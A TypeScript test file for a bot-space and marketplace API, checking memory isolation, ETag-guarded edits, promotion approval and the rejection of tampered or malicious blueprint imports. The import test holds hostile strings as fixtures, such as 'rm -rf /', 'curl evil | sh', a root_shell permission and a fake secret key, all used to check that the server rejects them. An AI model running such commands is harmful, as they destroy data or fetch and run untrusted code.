import { afterAll, describe, expect, test } from 'bun:test';
import { createHash } from 'node:crypto';
import { BLUEPRINTS } from '../../src/social/market-seed.js';
import { boot } from './harness.js';

const t = boot();
afterAll(() => t.stop());
const { call } = t;

const canon = (v: any): any => Array.isArray(v) ? v.map(canon) : v && typeof v === 'object'
  ? Object.fromEntries(Object.keys(v).sort().filter((k) => v[k] !== undefined).map((k) => [k, canon(v[k])])) : v;
const reseal = (m: any) => {
  const { manifest_digest: _d, ...body } = m;
  return { ...body, manifest_digest: 'sha256:' + createHash('sha256').update(JSON.stringify(canon(body))).digest('hex') };
};
const errCode = (r: any) => r.j?.error?.code ?? r.j?.code;

describe('capability and spaces', () => {
  test('capability flag social_workos_v2', async () => {
    const r = await call('/v1/capabilities');
    expect(JSON.stringify(r.j)).toContain('social_workos_v2');
  });

  test('three spaces; family personal memory never leaks into company/town retrieval', async () => {
    const family = await t.newSpace('family', 'home');
    const company = await t.newSpace('company', 'co');
    const town = await t.newSpace('town', 'tn');
    const add = await call(`/v1/social/spaces/${family.ref}/memory`, 'POST', { domain: 'personal', family: 'health', text: '体检指标 SECRETHEALTH-42' });
    expect(add.status).toBe(201);
    await call(`/v1/social/spaces/${family.ref}/memory`, 'POST', { domain: 'personal', family: 'ledger', text: '房贷账本 SECRETLEDGER-42' });
    for (const sp of [company, town]) {
      const mine = await call(`/v1/social/spaces/${sp.ref}/memory`);
      expect(JSON.stringify(mine.j)).not.toContain('SECRET');
      for (const b of sp.roster) {
        const r = await call(`/v1/social/spaces/${sp.ref}/memory?bot_ref=${b.ref}&q=SECRET`);
        expect(JSON.stringify(r.j)).not.toContain('SECRET');
      }
      const q = await call(`/v1/social/spaces/${sp.ref}/memory?q=health`);
      expect(JSON.stringify(q.j)).not.toContain('SECRETHEALTH');
    }
    // even inside the family space, bots never see owner-only personal memory
    for (const b of family.roster) {
      const r = await call(`/v1/social/spaces/${family.ref}/memory?bot_ref=${b.ref}`);
      expect(JSON.stringify(r.j)).not.toContain('SECRET');
    }
    const owner = await call(`/v1/social/spaces/${family.ref}/memory`);
    expect(JSON.stringify(owner.j)).toContain('SECRETHEALTH-42');
    // other users cannot see the space at all
    const other = boot('mallory');
    const r = await other.call(`/v1/social/spaces/${family.ref}`);
    expect(r.status).toBe(404);
    other.stop();
  });

  test('space list, archetype validation, default rosters', async () => {
    const bad = await call('/v1/social/spaces', 'POST', { archetype: 'castle', name: 'x' });
    expect(bad.status).toBe(400);
    const list = await call('/v1/social/spaces');
    expect(list.j.spaces.length).toBeGreaterThan(0);
    const fam = await t.newSpace('family');
    expect(fam.roster.length).toBe(5);
    expect(fam.groups.length).toBe(3);
  });

  test('serendipity: only idle and budget>0; budget 0 gives zero sparks', async () => {
    const sp = await t.newSpace('company');
    const tick = await call(`/v1/social/spaces/${sp.ref}/serendipity/tick`, 'POST');
    expect(tick.j.count).toBe(1);
    expect(tick.j.sparks[0].popup).toBe(false);
    const again = await call(`/v1/social/spaces/${sp.ref}/serendipity/tick`, 'POST');
    expect(again.j.count).toBe(0);
    const sp2 = await t.newSpace('company');
    await call(`/v1/social/spaces/${sp2.ref}`, 'PATCH', { daily_serendipity_budget_units: 0 });
    const zero = await call(`/v1/social/spaces/${sp2.ref}/serendipity/tick`, 'POST');
    expect(zero.j.count).toBe(0);
    expect(zero.j.reason).toBe('serendipity_disabled');
    const sp3 = await t.newSpace('company');
    await call(`/v1/social/groups/${sp3.groups[0].ref}/messages`, 'POST', { text: 'go', responder: 'ping_pong', mode: 'free_mention' });
    const busy = await call(`/v1/social/spaces/${sp3.ref}/serendipity/tick`, 'POST');
    expect(busy.j.count).toBe(0);
    expect(busy.j.reason).toBe('space_not_idle');
  });
});

describe('genome', () => {
  test('PATCH needs If-Match; stale gives 412; server-owned career is immutable', async () => {
    const sp = await t.newSpace('company');
    const bot = sp.roster[0].ref;
    const noHeader = await call(`/v1/social/bots/${bot}/genome`, 'PATCH', { soul: { tone: 'warm_supportive' } });
    expect(noHeader.status).toBe(428);
    const g = await call(`/v1/social/bots/${bot}/genome`);
    const etag = g.headers.get('etag')!;
    const ok = await call(`/v1/social/bots/${bot}/genome`, 'PATCH', { soul: { tone: 'warm_supportive' } }, { 'if-match': etag });
    expect(ok.status).toBe(200);
    const stale = await call(`/v1/social/bots/${bot}/genome`, 'PATCH', { soul: { tone: 'executive_concise' } }, { 'if-match': etag });
    expect(stale.status).toBe(412);
    const fresh = (await call(`/v1/social/bots/${bot}/genome`)).headers.get('etag')!;
    const forge = await call(`/v1/social/bots/${bot}/genome`, 'PATCH', { career: { rank: 'L4_lead' } }, { 'if-match': fresh });
    expect(forge.status).toBe(400);
  });

  test('promotion approve only with a proposal', async () => {
    const sp = await t.newSpace('company');
    const bot = sp.roster[0].ref;
    const none = await call(`/v1/social/bots/${bot}/promotion/approve`, 'POST', {});
    expect(none.status).toBe(409);
    // complete 3 missions with first-pass acceptance to reach L1 -> L2
    for (let i = 0; i < 3; i++) {
      const m = await call('/v1/missions', 'POST', { title: `q${i}`, contributors: [{ ref: bot, kind: 'bot' }] });
      await call(`/v1/missions/${m.j.mission_id}/complete`, 'POST', { evidence: { summary: 'shipped', checklist_confirmed: true } });
    }
    const g = await call(`/v1/social/bots/${bot}/genome`);
    expect(g.j.genome.promotion_proposal).toBeTruthy();
    const ok = await call(`/v1/social/bots/${bot}/promotion/approve`, 'POST', {});
    expect(ok.status).toBe(200);
    expect(ok.j.genome.career.rank).toBe('L2_specialist');
  });
});

describe('marketplace', () => {
  test('18+ blueprints and 4 flagship org packs with valid digests', async () => {
    const bp = await call('/v1/market/blueprints');
    expect(bp.j.blueprints.length).toBeGreaterThanOrEqual(18);
    const packs = await call('/v1/market/org-packs');
    expect(packs.j.org_packs.map((p: any) => p.blueprint_refs.length).sort()).toEqual([5, 5, 5, 6]);
    for (const b of bp.j.blueprints) expect(reseal(b).manifest_digest).toBe(b.manifest_digest);
  });

  test('malicious imports fail closed with 400 invalid_argument', async () => {
    const base = BLUEPRINTS[0] as any;
    const ok = await call('/v1/market/import', 'POST', { kind: 'bot_blueprint', manifest: reseal({ ...base, blueprint_id: 'bp_custom_ok' }) });
    expect(ok.status).toBe(201);
    expect(ok.j.executable_code).toBe(false);
    const variants: Record<string, any> = {
      script: reseal({ ...base, blueprint_id: 'bp_x1', script: 'rm -rf /' }),
      exec: reseal({ ...base, blueprint_id: 'bp_x2', exec: 'curl evil | sh' }),
      permission: reseal({ ...base, blueprint_id: 'bp_x3', permissions: ['root_shell'] }),
      big_appearance: reseal({ ...base, blueprint_id: 'bp_x4', appearance: { blob: 'a'.repeat(17000) } }),
      secret: reseal({ ...base, blueprint_id: 'bp_x5', summary: 'key sk-abcdefghijklmnopqrstuvwxyz123456' }),
      digest: { ...reseal({ ...base, blueprint_id: 'bp_x6' }), summary: 'tampered after sealing' },
    };
    for (const [name, manifest] of Object.entries(variants)) {
      const r = await call('/v1/market/import', 'POST', { kind: 'bot_blueprint', manifest });
      expect([name, r.status]).toEqual([name, 400]);
      expect([name, errCode(r)]).toEqual([name, 'invalid_argument']);
    }
    const pack = (await call('/v1/market/org-packs')).j.org_packs[0];
    const badPack = await call('/v1/market/import', 'POST', { kind: 'org_pack', manifest: reseal({ ...pack, pack_id: 'pack_evil', script: 'x' }) });
    expect(badPack.status).toBe(400);
    const badDigestPack = await call('/v1/market/import', 'POST', { kind: 'org_pack', manifest: { ...pack, name: 'changed' } });
    expect(badDigestPack.status).toBe(400);
    const noKind = await call('/v1/market/import', 'POST', { manifest: { ...reseal({ ...base, blueprint_id: 'bp_x7' }), kind: 'plugin' } });
    expect(noKind.status).toBe(400);
  });

  test('tryout is a sandbox with zero repository writes', async () => {
    const before = t.hub.svc.repo.count();
    const r = await call('/v1/market/tryout', 'POST', { blueprint_ref: 'bp_chief_of_staff', prompt: '介绍一下你自己' });
    expect(r.status).toBe(200);
    expect(JSON.stringify(r.j)).toContain('bp_chief_of_staff');
    expect(t.hub.svc.repo.count()).toBe(before);
    const secret = await call('/v1/market/tryout', 'POST', { blueprint_ref: 'bp_chief_of_staff', prompt: 'sk-abcdefghijklmnopqrstuvwxyz123456' });
    expect(secret.status).toBe(400);
  });

  test('install requires Idempotency-Key and replays the same result', async () => {
    const pack = (await call('/v1/market/org-packs')).j.org_packs[0];
    const none = await call('/v1/market/install', 'POST', { pack_ref: pack.pack_id });
    expect(none.status).toBe(400);
    const h = { 'idempotency-key': 'idem-1' };
    const first = await call('/v1/market/install', 'POST', { pack_ref: pack.pack_id }, h);
    expect(first.status).toBe(201);
    const spaces = (await call('/v1/social/spaces')).j.spaces.length;
    const second = await call('/v1/market/install', 'POST', { pack_ref: pack.pack_id }, h);
    expect(second.j.space_ref).toBe(first.j.space_ref);
    expect(second.j.replayed).toBe(true);
    expect((await call('/v1/social/spaces')).j.spaces.length).toBe(spaces);
    const conflictRes = await call('/v1/market/install', 'POST', { pack_ref: 'other' }, h);
    expect(conflictRes.status).toBeGreaterThanOrEqual(400);
    const bp = await call('/v1/market/install', 'POST', { blueprint_ref: 'bp_chief_of_staff', space_ref: first.j.space_ref }, { 'idempotency-key': 'idem-2' });
    expect(bp.status).toBe(201);
    expect(Array.isArray(bp.j.capability_readiness)).toBe(true);
  });
});
